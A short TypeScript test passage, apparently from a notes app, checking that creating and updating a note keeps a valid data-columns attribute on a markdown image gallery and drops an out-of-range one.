    const gallery = (open: string) => `<div ${open}>\n\n![a](https://cdn.example/a.png) ![b](https://cdn.example/b.png)\n\n</div>`;

    it('create_note and update_note keep data-columns, and drop one that is out of range', async () => {
        const { deps, store } = makeDrive();
        const { id } = await createNote(deps, { title: 'G', markdown: gallery('data-gallery="grid" data-columns="3"'), folderId: 'FW' });
        expect(markdownOf(store.get(id)!.blob).trim()).toBe(gallery('data-gallery="grid" data-columns="3"'));

        await updateNote(deps, { id, markdown: gallery('data-gallery="masonry" data-columns="9"') });
        expect(markdownOf(store.get(id)!.blob).trim()).toBe(gallery('data-gallery="masonry"'));
    });
});
